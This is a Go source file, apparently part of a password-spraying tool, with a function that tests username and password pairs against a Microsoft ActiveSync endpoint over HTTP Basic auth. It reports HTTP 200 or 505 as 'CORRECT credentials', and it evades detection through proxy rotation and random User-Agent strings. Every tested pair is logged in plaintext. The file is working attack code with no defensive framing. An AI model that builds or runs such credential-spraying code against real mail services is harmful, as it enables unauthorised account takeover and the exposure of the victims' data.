package main

import "encoding/base64"

// activesync.go tests credentials against the Microsoft Server ActiveSync
// endpoint, used when the target has no custom ADFS sign-in page.
//
// ActiveSync answers HTTP Basic auth directly: HTTP 200 (or 505) means the
// credentials are valid; anything else means they are not.

func (s *Sprayer) checkActiveSync(cred Credential, counter, total int) bool {
	// A cookie jar shared across both requests reproduces a browser "session".
	jar := newCookieJar()

	// First request primes the session (cookies); its result is not judged.
	initResp, err := doRequest("GET", activeSyncURL, nil, "", s.currentProxy, jar)
	debugRequest(s.cfg, "ActiveSync session init", "GET", activeSyncURL, nil, "", initResp, err, s.currentProxy)
	if err != nil {
		printError("Error during ActiveSync session initialization: %v", err)
	}

	// Second request carries the Basic-auth header with the candidate creds.
	authValue := base64.StdEncoding.EncodeToString([]byte(cred.User + ":" + cred.Password))
	headers := map[string]string{
		"Authorization":             "Basic " + authValue,
		"Upgrade-Insecure-Requests": "1",
		"Accept-Language":           "en-US,en;q=0.5",
		"User-Agent":                randomUserAgent(),
	}

	resp, err := doRequest("GET", activeSyncURL, headers, "", s.currentProxy, jar)
	debugRequest(s.cfg, "ActiveSync auth check", "GET", activeSyncURL, headers, "", resp, err, s.currentProxy)
	if err != nil {
		printError("[%d/%d] %s - Request error (pair left untested): %v", counter, total, now(), err)
		return false
	}

	// HTTP 200 and 505 both indicate accepted credentials for this endpoint.
	if resp.statusCode == 200 || resp.statusCode == 505 {
		printSuccess("[%d/%d] %s - CORRECT credentials found: %s:%s", counter, total, now(), cred.User, cred.Password)
		writeTested(s.cfg.LogFile, cred, "CORRECT", s.currentIP)
		return true
	}

	printFailure("[%d/%d] %s - Incorrect credentials: %s:%s", counter, total, now(), cred.User, cred.Password)
	writeTested(s.cfg.LogFile, cred, "FAILED", s.currentIP)
	return false
}
